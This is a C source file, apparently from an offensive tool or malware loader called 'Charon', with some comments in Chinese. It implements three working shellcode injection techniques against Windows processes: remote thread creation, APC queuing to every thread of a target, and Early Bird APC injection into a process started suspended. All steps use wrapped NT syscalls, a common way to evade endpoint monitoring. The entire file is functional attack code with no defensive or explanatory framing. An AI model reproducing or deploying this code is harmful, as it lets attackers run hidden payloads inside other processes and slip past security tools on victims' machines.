#include "Inject.h"
#include "Common.h"
#include "Globals.h"
#include "Memory.h"
#include "Syscalls.h"

#define SYSTEM_PROCESS_INFORMATION_CLASS 5

/** @brief 释放目标进程中已申请的远程内存区域 */
static VOID FreeRemoteRegion(HANDLE hProcess, PVOID remoteAddr) {
    if (hProcess && remoteAddr) {
        PVOID  addr = remoteAddr;
        SIZE_T freeSize = 0;
        CHARON_NT(NtFreeVirtualMemory)(hProcess, &addr, &freeSize, MEM_RELEASE);
    }
}

/** @brief 在目标进程中分配 RX 内存并写入负载，失败时自动释放已分配区域 */
static PVOID StageRemotePayload(HANDLE hProcess, const ShellCode* sc) {
    if (!hProcess || !sc || !sc->code || !sc->len) {
        return NULL;
    }

    PVOID  regionAddress = NULL;
    SIZE_T regionSize = sc->len;

    if (!NT_SUCCESS(CHARON_NT(NtAllocateVirtualMemory)(
            hProcess,
            &regionAddress,
            0,
            &regionSize,
            MEM_COMMIT | MEM_RESERVE,
            PAGE_READWRITE))) {
        return NULL;
    }

    ULONG oldProtect = 0;
    if (NT_SUCCESS(CHARON_NT(NtWriteVirtualMemory)(hProcess, regionAddress, sc->code, sc->len, NULL)) &&
        NT_SUCCESS(CHARON_NT(NtProtectVirtualMemory)(hProcess, &regionAddress, &regionSize, PAGE_EXECUTE_READ, &oldProtect))) {
        return regionAddress;
    }

    FreeRemoteRegion(hProcess, regionAddress);
    return NULL;
}

/** @brief 查询系统进程与线程快照缓冲区（调用方需通过 MemFree 释放） */
static PBYTE QuerySystemProcessSnapshot(VOID) {
    ULONG bufSize = 0x10000;
    PBYTE buf = (PBYTE)MemAlloc(bufSize);
    if (!buf) {
        return NULL;
    }

    for (DWORD attempt = 0; attempt < 8; attempt++) {
        ULONG    retLen = 0;
        NTSTATUS status = CHARON_NT(NtQuerySystemInformation)(
            SYSTEM_PROCESS_INFORMATION_CLASS,
            buf,
            bufSize,
            &retLen);
        if (NT_SUCCESS(status)) {
            return buf;
        }
        if (status != STATUS_INFO_LENGTH_MISMATCH) {
            break;
        }

        MemFree((PVOID*)&buf);
        bufSize = (retLen > bufSize) ? (retLen + 0x4000) : (bufSize * 2);
        buf = (PBYTE)MemAlloc(bufSize);
        if (!buf) {
            return NULL;
        }
    }

    MemFree((PVOID*)&buf);
    return NULL;
}

bool RemoteThreadInject(DWORD pid, ShellCode* sc) {
    if (!pid || !sc || !sc->code || !sc->len) {
        return false;
    }

    bool              ok = false;
    HANDLE            hProcess = NULL;
    HANDLE            hThread = NULL;
    PVOID             remoteAddr = NULL;
    CLIENT_ID         clientId = { 0 };
    OBJECT_ATTRIBUTES objectAttributes = { 0 };

    clientId.UniqueProcess = (HANDLE)(ULONG_PTR)pid;
    objectAttributes.Length = sizeof(OBJECT_ATTRIBUTES);

    if (NT_SUCCESS(CHARON_NT(NtOpenProcess)(
            &hProcess,
            PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | PROCESS_VM_WRITE,
            &objectAttributes,
            &clientId))) {
        remoteAddr = StageRemotePayload(hProcess, sc);
        if (remoteAddr) {
            if (NT_SUCCESS(CHARON_NT(NtCreateThreadEx)(
                    &hThread,
                    THREAD_ALL_ACCESS,
                    NULL,
                    hProcess,
                    remoteAddr,
                    NULL,
                    0,
                    0,
                    0,
                    0,
                    NULL))) {
                ok = true;
            } else {
                FreeRemoteRegion(hProcess, remoteAddr);
            }
        }
    }

    if (hThread) {
        CHARON_NT(NtClose)(hThread);
    }
    if (hProcess) {
        CHARON_NT(NtClose)(hProcess);
    }

    return ok;
}

bool ApcInject(DWORD pid, ShellCode* sc) {
    if (!pid || !sc || !sc->code || !sc->len) {
        return false;
    }

    HANDLE            hProcess = NULL;
    CLIENT_ID         clientId = { 0 };
    OBJECT_ATTRIBUTES objectAttributes = { 0 };

    clientId.UniqueProcess = (HANDLE)(ULONG_PTR)pid;
    objectAttributes.Length = sizeof(OBJECT_ATTRIBUTES);

    if (!NT_SUCCESS(CHARON_NT(NtOpenProcess)(
            &hProcess,
            PROCESS_VM_OPERATION | PROCESS_VM_WRITE,
            &objectAttributes,
            &clientId))) {
        return false;
    }

    PVOID remoteAddr = StageRemotePayload(hProcess, sc);
    if (!remoteAddr) {
        CHARON_NT(NtClose)(hProcess);
        return false;
    }

    DWORD queuedCount = 0;
    PBYTE procBuf = QuerySystemProcessSnapshot();
    if (procBuf) {
        PSYSTEM_PROCESS_INFORMATION spi = (PSYSTEM_PROCESS_INFORMATION)procBuf;
        for (;;) {
            if ((DWORD)(ULONG_PTR)spi->UniqueProcessId == pid) {
                /* 注意：向所有可打开线程投递 APC，若多个线程进入 alertable 等待，负载可能被执行多次 */
                for (ULONG i = 0; i < spi->NumberOfThreads; i++) {
                    HANDLE            hThread = NULL;
                    OBJECT_ATTRIBUTES threadOa = { 0 };
                    CLIENT_ID         threadCid = spi->Threads[i].ClientId;

                    threadOa.Length = sizeof(OBJECT_ATTRIBUTES);
                    if (NT_SUCCESS(CHARON_NT(NtOpenThread)(&hThread, THREAD_SET_CONTEXT, &threadOa, &threadCid))) {
                        if (NT_SUCCESS(CHARON_NT(NtQueueApcThread)(
                                hThread,
                                (PKNORMAL_ROUTINE)remoteAddr,
                                NULL,
                                NULL,
                                NULL))) {
                            queuedCount++;
                        }
                        CHARON_NT(NtClose)(hThread);
                    }
                }
                break;
            }
            if (spi->NextEntryOffset == 0) {
                break;
            }
            spi = (PSYSTEM_PROCESS_INFORMATION)((PBYTE)spi + spi->NextEntryOffset);
        }
        MemFree((PVOID*)&procBuf);
    }

    if (queuedCount == 0) {
        FreeRemoteRegion(hProcess, remoteAddr);
    }

    CHARON_NT(NtClose)(hProcess);
    return queuedCount > 0;
}

bool EarlyBirdApcInject(LPCWSTR targetPath, ShellCode* sc) {
    if (!targetPath || targetPath[0] == L'\0' || !sc || !sc->code || !sc->len) {
        return false;
    }

    STARTUPINFOW        si = { 0 };
    PROCESS_INFORMATION pi = { 0 };
    si.cb = sizeof(STARTUPINFOW);

    if (!API.CreateProcessW(
            targetPath,
            NULL,
            NULL,
            NULL,
            FALSE,
            CREATE_SUSPENDED,
            NULL,
            NULL,
            &si,
            &pi)) {
        return false;
    }

    bool  ok = false;
    PVOID remoteAddr = StageRemotePayload(pi.hProcess, sc);
    if (remoteAddr) {
        if (NT_SUCCESS(CHARON_NT(NtQueueApcThread)(
                pi.hThread,
                (PKNORMAL_ROUTINE)remoteAddr,
                NULL,
                NULL,
                NULL))) {
            if (NT_SUCCESS(CHARON_NT(NtResumeThread)(pi.hThread, NULL))) {
                ok = true;
            }
        }
    }

    if (!ok) {
        FreeRemoteRegion(pi.hProcess, remoteAddr);
        CHARON_NT(NtTerminateProcess)(pi.hProcess, 1);
    }

    if (pi.hThread) {
        CHARON_NT(NtClose)(pi.hThread);
    }
    if (pi.hProcess) {
        CHARON_NT(NtClose)(pi.hProcess);
    }

    return ok;
}
